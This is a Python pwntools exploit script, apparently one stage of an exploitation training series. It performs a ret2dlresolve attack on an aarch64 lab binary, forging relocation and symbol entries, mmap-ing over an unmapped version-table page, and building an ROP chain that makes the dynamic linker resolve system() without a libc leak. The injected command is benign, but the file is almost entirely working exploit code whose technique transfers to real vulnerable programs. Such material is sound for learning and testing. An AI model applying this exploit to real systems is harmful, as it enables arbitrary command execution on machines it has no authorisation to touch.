"""ret2dlresolve（libc を漏らさずに system を解決）（Lv21）。"""

from .common import *

from . import marker as stage_marker

__NR_MMAP = 222
R_AARCH64_JUMP_SLOT = 1026
PROT_READ_WRITE = 3
MAP_PRIVATE_ANON_FIXED = 0x32
STAGE_BUF_SIZE = 1024
RESOLVED_GOT_OFF = 0x300   # stage[0x300:0x308] を _dl_fixup の解決値書き込み先に使う（T161）
VERSYM_MMAP_LEN = 0x2000   # DT_VERSYM + 2*sym_index がページ境界を跨いでも覆える 2 ページ分


def _find_dl_layout(stage: int, rela_plt: int, dynsym: int, got2: int, cmd_len: int):
    """`stage` 内で .dynsym 整列・3 の倍数 reloc_arg 条件を満たす偽配置を探索する。"""
    sym_start = (dynsym - stage) % 24 or 24
    for sym_off in range(sym_start, 400, 24):
        for rela_off in range(0, 400, 8):
            if rela_off + 24 > sym_off:
                continue
            name_off = sym_off + 24
            cmd_off = name_off + 7
            if cmd_off + cmd_len + 1 > 1000:
                continue
            if (stage + sym_off - dynsym) % 24:      # 偽シンボルは .dynsym の倍数位置
                continue
            byte_off = (stage + rela_off) - rela_plt
            if (byte_off + 24) % 3:                  # reloc_arg が 3 で割り切れる必要
                continue
            return {
                "rela_off": rela_off,
                "sym_off": sym_off,
                "name_off": name_off,
                "cmd_off": cmd_off,
                "sym_index": (stage + sym_off - dynsym) // 24,
                "F": got2 + (byte_off + 24) // 3,
            }
    return None


def _build_dl_stage_and_chain(elf: ELF, layout: dict, cmd: bytes) -> tuple[bytes, bytes, int]:
    """偽装 `.bss` セクション内容と mmap + PLT0 起動の ROP チェーンを組み立てる。"""
    S = elf.symbols
    stage = S["stage"]
    dynstr = elf.get_section_by_name(".dynstr").header.sh_addr
    versym = elf.get_section_by_name(".gnu.version").header.sh_addr
    plt0 = elf.get_section_by_name(".plt").header.sh_addr

    payload = bytearray(STAGE_BUF_SIZE)
    o = layout["rela_off"]
    payload[o:o + 8] = p64(stage + RESOLVED_GOT_OFF)             # 解決結果の書き込み先
    payload[o + 8:o + 16] = p64((layout["sym_index"] << 32) | R_AARCH64_JUMP_SLOT)
    s = layout["sym_off"]
    payload[s:s + 4] = p32(stage + layout["name_off"] - dynstr)  # st_name は .dynstr 相対
    payload[s + 4] = 0x12                                        # STB_GLOBAL | STT_FUNC
    payload[layout["name_off"]:layout["name_off"] + 7] = b"system\x00"
    payload[layout["cmd_off"]:layout["cmd_off"] + len(cmd) + 1] = cmd + b"\x00"
    cmd_addr = stage + layout["cmd_off"]

    versym_page = (versym + layout["sym_index"] * 2) & ~0xFFF
    chain  = p64(S["gadget_set_x0"]) + p64(versym_page)          # 未マップの穴を埋める
    chain += p64(S["gadget_set_x1"]) + p64(VERSYM_MMAP_LEN)
    chain += p64(S["gadget_set_x2"]) + p64(PROT_READ_WRITE)
    chain += p64(S["gadget_set_x3"]) + p64(MAP_PRIVATE_ANON_FIXED)
    chain += p64(S["gadget_set_x4"]) + p64(0xFFFFFFFFFFFFFFFF)
    chain += p64(S["gadget_set_x5"]) + p64(0)
    chain += p64(S["gadget_set_x8"]) + p64(__NR_MMAP)
    chain += p64(S["gadget_svc_next"])
    chain += p64(S["gadget_set_x0"]) + p64(0)
    chain += p64(cmd_addr) + p64(S["gadget_set_x16"])
    chain += p64(layout["F"]) + p64(plt0)
    return bytes(payload), chain, plt0


def main() -> bool:
    """ret2dlresolve。libc のアドレスを漏らさずに動的リンカへ system を解決させる。

    aarch64 の _dl_runtime_resolve は relocation の指定をスタックではなく x16 から作る。
    PLT0 は x16 を積んでから解決ルーチンを呼び、ルーチンは
        reloc_arg = 3 * (&GOT[n] - &GOT[2]) - 24
    を計算する。&GOT[n] は計算にしか使われないので、x16 に任意の 64 ビット値を渡せば
    reloc_arg を好きな値（＝.rela.plt からのバイトオフセット）にできる。

    さらに _dl_fixup は DT_VERSYM を sym_index で引く。偽シンボルは .bss に置くので
    index が大きく、その読み先（0x402ee4）はバイナリのセグメントの隙間で未マップ。
    そこで先に mmap(MAP_FIXED) でその穴を埋めてから解決させる。
    """
    elf = ELF(binary("hello_aarch64_dl"), checksec=False)
    stage = elf.symbols["stage"]
    rela_plt = elf.get_section_by_name(".rela.plt").header.sh_addr
    dynsym = elf.get_section_by_name(".dynsym").header.sh_addr
    got2 = elf.get_section_by_name(".got.plt").header.sh_addr + 16
    cmd = f"id;uname${{IFS}}-m;echo${{IFS}}{stage_marker(21)}${{IFS}}OK".encode()

    layout = _find_dl_layout(stage, rela_plt, dynsym, got2, len(cmd))
    if not layout:
        log.failure("stage 内の .rela.plt / .dynsym 擬似配置が決まらなかった")
        return False

    stage_buf, chain, plt0 = _build_dl_stage_and_chain(elf, layout, cmd)
    io = process(binary("hello_aarch64_dl"))
    try:
        io.send(stage_buf)
        io.send(b"A" * OFFSET + chain)
        io.shutdown("send")
        out = io.recvall(timeout=6).decode(errors="replace")
    finally:
        io.close()
    log.success(f"sym_index={layout['sym_index']} F={layout['F']:#x} plt0={plt0:#x}（libc のリーク無し）")
    print(out[-OUT_TAIL:])
    return f"{stage_marker(21)} OK" in out


def run() -> bool:
    """段階を実行して成否を返す。"""
    return main()
